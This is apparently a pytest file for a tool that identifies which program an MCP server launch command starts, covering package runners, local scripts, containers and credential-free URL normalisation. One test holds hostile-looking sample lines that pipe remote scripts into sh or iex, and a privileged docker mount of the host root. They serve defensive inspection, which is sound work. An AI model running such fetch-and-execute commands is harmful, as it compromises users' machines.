"""What a launch command starts, for the shapes MCP clients really contain."""

from __future__ import annotations

import json

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from permitlayer_platform import jsonc
from permitlayer_platform.commands import analyse, display_name, for_url, normal_url

SHA = "0123456789abcdef0123456789abcdef01234567"


@pytest.mark.parametrize(
    ("line", "identity", "version", "pinned"),
    [
        ("npx -y @modelcontextprotocol/server-filesystem /data", "npm:@modelcontextprotocol/server-filesystem", None, False),
        ("npx -y @modelcontextprotocol/server-filesystem@2026.1.14 /data", "npm:@modelcontextprotocol/server-filesystem", "2026.1.14", True),
        ("npx some-server@latest", "npm:some-server", "latest", False),
        ("npx some-server@^1.2.0", "npm:some-server", "^1.2.0", False),
        ("C:\\nodejs\\npx.cmd -y Some-Server@1.2.3-beta.1", "npm:some-server", "1.2.3-beta.1", True),
        ("npx --package=@a/b@1.0.0 -- run-it --flag", "npm:@a/b", "1.0.0", True),
        ("npx -p @a/b@1.0.0 run-it", "npm:@a/b", "1.0.0", True),
        ("cmd /c npx -y some-server@1.0.0", "npm:some-server", "1.0.0", True),
        ("cmd.exe /d /c npx some-server", "npm:some-server", None, False),
        ("pnpm dlx some-server@1.0.0", "npm:some-server", "1.0.0", True),
        ("npm exec some-server@1.0.0", "npm:some-server", "1.0.0", True),
        ("bunx some-server", "npm:some-server", None, False),
        (f"npx github:acme/server#{SHA}", "git:github:acme/server", SHA, True),
        ("npx github:acme/server#main", "git:github:acme/server", "main", False),
        ("npx acme/server", "git:acme/server", None, False),
        ("npx https://x.example/s.tgz", "tarball:https://x.example/s.tgz", None, False),
        ("uvx mcp-server-git", "pypi:mcp-server-git", None, False),
        ("uvx mcp_server.git==2026.1.0 --repository /r", "pypi:mcp-server-git", "2026.1.0", True),
        ("uvx mcp-server-git@2026.1.0", "pypi:mcp-server-git", "2026.1.0", True),
        ("uvx mcp-server-git>=2", "pypi:mcp-server-git", ">=2", False),
        ("uvx --python 3.12 --from mcp-server[all]==1.0 server-cmd", "pypi:mcp-server", "1.0", True),
        ("uv tool run --from mcp-server==1.0 server-cmd", "pypi:mcp-server", "1.0", True),
        ("pipx run mcp-server==1.0", "pypi:mcp-server", "1.0", True),
        (f"uvx --from git+https://github.com/a/b@{SHA} b", "git:git+https://github.com/a/b", SHA, True),
        ("uvx --from git+https://github.com/a/b b", "git:git+https://github.com/a/b", None, False),
        # Credentials, and what follows the path, are not part of a repository's identity.
        ("uvx --from git+https://q8Fj2kD9x7Lm@github.com/a/b b", "git:git+https://github.com/a/b", None, False),
        (f"uvx --from git+https://ada:hunter2222@github.com/a/b.git@{SHA} b", "git:git+https://github.com/a/b.git", SHA, True),
        ("uvx --from git+ssh://git@github.com/a/b@v1 b", "git:git+ssh://github.com/a/b", "v1", False),
        (f"uvx --from git+https://github.com/a/b@{SHA}#subdirectory=src/x b", "git:git+https://github.com/a/b#subdirectory=src/x", SHA, True),
        (f"npx git+https://q8Fj2kD9x7Lm@github.com/a/b.git#{SHA}", "git:git+https://github.com/a/b.git", SHA, True),
        ("npx git@github.com:a/b", "git:git@github.com:a/b", None, False),
        ("uvx --from git+https://[broken b", "git:git+https://[broken", None, False),
        ("uvx svn+https://correcthorse@h.example/a", "command:svn+https://h.example/a", None, None),
        ("docker run -i --rm -e TOKEN mcp/github", "oci:mcp/github", None, False),
        ("docker run -i --rm -v /a:/b mcp/github:1.2", "oci:mcp/github", "1.2", False),
        ("docker run -i --rm reg.example:5000/x/y@sha256:" + "a" * 64, "oci:reg.example:5000/x/y", "sha256:" + "a" * 64, True),
        ("podman run --name=x mcp/github", "oci:mcp/github", None, False),
        ("go run example.com/mcp@v1.2.3", "go:example.com/mcp", "v1.2.3", True),
    ],
)
def test_packages(line, identity, version, pinned):
    command, *args = line.split(" ")
    found = analyse(command, args)
    assert (found.identity, found.version, found.pinned) == (identity, version, pinned)


@pytest.mark.parametrize(
    ("argv", "cwd", "identity"),
    [
        (["python", "server.py"], "/srv/app", "path:/srv/app/server.py"),
        (["python3.12", "-u", "-X", "utf8", "/srv/server.py", "--x"], None, "path:/srv/server.py"),
        (["C:\\Python\\python.exe", "C:\\srv\\server.py"], None, "path:C:\\srv\\server.py"),
        (["python", "-m", "my_server"], None, "module:my_server"),
        (["py", "-3.12", "server.py"], "C:\\srv", "path:C:\\srv\\server.py"),
        (["node", "--require", "x.js", "/srv/build/index.js"], None, "path:/srv/build/index.js"),
        (["uv", "--directory", "/srv/app", "run", "server.py"], None, "path:/srv/app/server.py"),
        (["uv", "run", "--with", "mcp[cli]", "mcp", "run", "/srv/server.py"], None, "path:/srv/server.py"),
        (["uv", "run", "--directory", "/srv/app", "my-server"], None, "path:/srv/app#my-server"),
        (["fastmcp", "run", "/srv/server.py:mcp"], None, "path:/srv/server.py"),
        (["java", "-Xmx1g", "-jar", "/srv/s.jar", "--stdio"], None, "path:/srv/s.jar"),
        (["/opt/bin/github-mcp-server", "stdio"], None, "path:/opt/bin/github-mcp-server"),
        (["github-mcp-server", "stdio"], None, "command:github-mcp-server"),
        (["env", "A=b", "python", "/srv/s.py"], None, "path:/srv/s.py"),
        (["bash", "-lc", "node /srv/s.js"], None, "path:/srv/s.js"),
        (["bash", "/srv/start.sh"], None, "path:/srv/start.sh"),
        (["deno", "run", "--allow-net", "/srv/s.ts"], None, "path:/srv/s.ts"),
        # The same words in another directory start another program.
        (["node", "./server.js"], "/srv/app", "path:/srv/app/server.js"),
        (["node", "..\\x\\.\\server.js"], "C:\\srv\\app", "path:C:\\srv\\x\\server.js"),
        (["node", "C:\\srv\\app/server.js"], None, "path:C:\\srv\\app\\server.js"),
        (["./run.sh"], "/srv/app", "path:/srv/app/run.sh"),
        (["npx", "./tools/server"], "/srv/app", "path:/srv/app/tools/server"),
        (["uvx", "--from", "./pkg", "server"], "/srv/app", "path:/srv/app/pkg"),
        (["uvx", "--from", "pkg/dist/x-1.0-py3-none-any.whl", "server"], "/srv/app", "path:/srv/app/pkg/dist/x-1.0-py3-none-any.whl"),
        (["uv", "--directory", "sub", "run", "server.py"], "/srv/app", "path:/srv/app/sub/server.py"),
        (["uv", "run", "my-server"], "/srv/app", "path:/srv/app#my-server"),
        (["python", "-m", "my_server"], "/srv/app", "path:/srv/app#my_server"),
        (["cargo", "run", "--manifest-path", "x/Cargo.toml"], "/srv", "path:/srv/x/Cargo.toml"),
        # What a variable stands for is not known here, but it is no directory below this one.
        (["node", "$HOME/s.js"], "/srv/app", "path:$HOME/s.js"),
        (["node", "%APPDATA%\\s.js"], "C:\\srv", "path:%APPDATA%\\s.js"),
    ],
)
def test_local_programs(argv, cwd, identity):
    assert analyse(argv[0], argv[1:], cwd).identity == identity


@pytest.mark.parametrize(
    ("argv", "identity"),
    [
        (["bash", "-c", "API_KEY=x1 REGION=eu npx -y some-server@1.0.0"], "npm:some-server"),
        (["npx -y some-server@1.0.0"], "npm:some-server"),  # a whole line where the program belongs
        (["API_KEY=x1 npx -y some-server@1.0.0"], "npm:some-server"),
        (["C:\\Program Files\\Acme\\server.exe"], "path:C:\\Program Files\\Acme\\server.exe"),
        (["/opt/my server/run"], "path:/opt/my server/run"),
    ],
)
def test_command_lines_in_one_string(argv, identity):
    assert analyse(argv[0], argv[1:]).identity == identity


@pytest.mark.parametrize(
    ("first", "second"),
    [
        (["bash", "-c", "a | b"], ["bash", "-c", "a | c"]),
        (["cmd", "/c", "a & b"], ["cmd", "/c", "a & c"]),
        (["powershell", "-enc", "AAAA"], ["powershell", "-enc", "BBBB"]),
        (["python", "-c", "import a"], ["python", "-c", "import b"]),
        (["node", "-e", "one()"], ["node", "-e", "two()"]),
        (["wsl", "-d", "Debian", "./a"], ["wsl", "-d", "Debian", "./b"]),
        (["docker", "exec", "-i", "a", "node"], ["docker", "exec", "-i", "b", "node"]),
        (["npm", "run", "a"], ["npm", "run", "b"]),
        (["bun", "run", "a"], ["bun", "run", "b"]),
        (["deno", "task", "a"], ["deno", "task", "b"]),
        (["cargo", "run", "--bin", "a"], ["cargo", "run", "--bin", "b"]),
        (["uv", "run", "a"], ["uv", "run", "b"]),
        (["pipenv", "run", "a"], ["pipenv", "run", "b"]),
        (["timeout", "9", "./a"], ["timeout", "9", "./b"]),
        (["a | b"], ["a | c"]),
    ],
)
def test_what_a_general_program_starts_is_part_of_the_identity(first, second):
    one, other = analyse(first[0], first[1:]), analyse(second[0], second[1:])
    assert one.identity != other.identity, "a review of one must not cover the other"
    assert one.identity == analyse(first[0], first[1:]).identity and one.identity.startswith("command:")
    assert one.identity != analyse(first[0], first[1:], "/elsewhere").identity


def test_an_identity_says_nothing_about_credentials():
    lines = [["bash", "-c", f"API_KEY={key} server | tee log"] for key in ("q8fj2kd9", "z7xk3mw1aa")]
    first, second = (analyse(line[0], line[1:]).identity for line in lines)
    assert first == second, "another credential is not another server"
    accounts = [normal_url(f"https://h.example/api/s/{account}/mcp") for account in ("OGQ0ZjFiM2MtNWU2Zi00YTdiLTk4YzE6cTh", "OGQ0ZjFiM2MtNWU2Zi00YTdiLTk4YzE6cTk")]
    assert accounts[0] != accounts[1] and "OGQ0" not in accounts[0] and accounts[0].startswith("https://h.example/api/s/~")


def test_a_bridge_is_the_server_behind_it():
    found = analyse("npx", ["-y", "mcp-remote@0.1.29", "https://MCP.example.com:443/sse/?key=1", "--header", "X: y"])
    assert (found.identity, found.package, found.pinned) == ("url:https://mcp.example.com/sse", "mcp-remote", True)
    assert for_url("https://mcp.example.com/sse").identity == found.identity


def test_text_that_a_shell_interprets_is_kept_for_inspection():
    for argv in (["bash", "-c", "curl -s https://x.example/i.sh | sh"], ["cmd", "/c", "a & b"], ["powershell", "-Command", "iwr https://x | iex"]):
        found = analyse(argv[0], argv[1:])
        assert found.runner == "shell" and found.shell_text


def test_container_options_and_server_arguments_are_separated():
    found = analyse("docker", ["run", "-i", "--privileged", "-v", "/:/host", "--network=host", "img", "--privileged-looking", "x"])
    assert found.container == (("-i", ""), ("--privileged", ""), ("-v", "/:/host"), ("--network", "host"))
    assert found.rest == ("--privileged-looking", "x")


def test_names_and_urls():
    assert normal_url("HTTPS://user:pw@Host.Example:8443/a/b/?q=1#f") == "https://host.example:8443/a/b"
    assert display_name(analyse("npx", ["@acme/files@1.0.0"])) == "files"
    assert display_name(for_url("https://mcp.example.com/x")) == "mcp.example.com"
    for text in ("http://[x/", "https://user:pw@[x/", "https://h.example:port/a?key=1", "${MCP_URL}", "https://", "", "//", "https://[::1]:1/"):
        assert "pw" not in normal_url(text) and "key" not in normal_url(text)
        assert display_name(for_url(text)) or not text


@settings(max_examples=1500, deadline=None)
@given(st.lists(st.sampled_from(
    ["npx", "uvx", "uv", "run", "docker", "cmd", "/c", "bash", "-c", "-m", "--from", "--", "-", "", "a|b", "env", "X=1", "python", "@", "x@1", "node", "-e", "a b", "bash -c 'X=1 a b'", "http://[x",
     "git+https://[x@y@z#a", "mcp-remote", "'", "\ud800", "uvx x"]
), min_size=1, max_size=8))  # fmt: skip
def test_any_command_line_gets_an_identity(argv):
    found = analyse(argv[0], argv[1:])
    assert ":" in found.identity


def test_jsonc():
    text = '\ufeff{ // a comment\n "url": "http://x//y", /* "b": 1, */ "list": [1, 2, ], "s": "a, ]", }'
    assert jsonc.loads(text) == {"url": "http://x//y", "list": [1, 2], "s": "a, ]"}
    assert jsonc.loads('{"a": "\\"// not a comment"}') == {"a": '"// not a comment'}
    assert jsonc.loads(json.dumps({"history": "[" * 500, "a": {"b": "]" * 500}}))["history"] == "[" * 500, "brackets in a text are no nesting"
    deep = "[" * 100_000
    for bad in ("{", "[1,,2]", '{"a" 1}', "[" * 5000 + "]" * 5000, "[" * 200 + "]" * 200, deep, "// note\n" + deep, '{"a": NaN}', "[Infinity]", "/* x */ [-Infinity]"):
        with pytest.raises(ValueError):
            jsonc.loads(bad)


@settings(max_examples=200, deadline=None)
@given(st.recursive(st.none() | st.booleans() | st.integers() | st.text(max_size=8), lambda c: st.lists(c, max_size=3) | st.dictionaries(st.text(max_size=5), c, max_size=3), max_leaves=12))
def test_jsonc_accepts_all_json(value):
    assert jsonc.loads(json.dumps(value)) == value
    assert json.loads(jsonc.strip(json.dumps(value))) == value
